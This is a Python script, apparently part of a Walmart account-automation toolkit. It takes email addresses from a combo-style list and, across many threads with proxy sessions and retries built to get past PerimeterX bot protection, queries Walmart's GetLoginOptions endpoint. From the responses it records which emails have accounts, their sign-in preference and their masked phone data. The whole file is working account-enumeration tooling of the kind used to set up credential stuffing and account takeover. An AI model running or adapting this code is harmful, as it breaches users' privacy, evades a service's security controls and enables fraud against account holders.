"""GetLoginOptions-only existence probe (no Hero rental, no SignUp).
usage: python probe_exists.py <emails_file> <out_file> <workers> [limit]
Writes lines: email|STATUS  (CREATE=free, PASSWORD/other=taken, ERR=unknown)."""
import sys, json, time, threading
from concurrent.futures import ThreadPoolExecutor
import config, walmart, careers_signup, pkce, smsgen

src, out, workers = sys.argv[1], sys.argv[2], int(sys.argv[3])
limit = int(sys.argv[4]) if len(sys.argv) > 4 else None
emails = [l.split(":")[0].strip() for l in open(src, encoding="utf-8") if l.strip()]
done = set()
try:
    done = {l.split("|")[0] for l in open(out, encoding="utf-8") if "|ERR" not in l}
except Exception:
    pass
emails = [e for e in emails if e not in done][:limit]
lock = threading.Lock()

def probe(email):
    for attempt in range(4):
        sess = None
        try:
            sess, proxy = careers_signup._bootstrap_with_retry()
            verifier, challenge = pkce.new_pkce()
            walmart.new_state()
            sess.jar.set("walmart-identity-web-code-verifier", verifier)
            smsgen._warmup(sess, proxy, challenge)
            gl = {"input": {"loginId": email, "loginIdType": "EMAIL", "ssoOptions": walmart.sso(challenge)}}
            r = careers_signup._with_px_retry(sess, proxy, lambda: smsgen._idp(
                sess, "GetLoginOptions", "query GetLoginOptions", walmart.Q_GET_LOGIN_OPTIONS, gl), max_retries=10)
            d = json.loads(r["body"])["data"]["getLoginOptions"]
            lo = d.get("loginOptions")
            if lo is None:
                st = "ERR:" + str(d.get("errors"))[:60]
            else:
                st = str(lo.get("signInPreference"))
                ph = lo.get("phone") or lo.get("maskedPhone") or ""
                st += f"|{json.dumps(lo)[:160]}"
            return st
        except Exception as e:
            st = f"ERR:{type(e).__name__}:{str(e)[:60]}"
        finally:
            try:
                smsgen._free(sess)
            except Exception:
                pass
    return st

def work(e):
    st = probe(e)
    with lock:
        open(out, "a", encoding="utf-8").write(f"{e}|{st}\n")
    print(e, st[:80], flush=True)

with ThreadPoolExecutor(workers) as ex:
    list(ex.map(work, emails))
print("DONE")
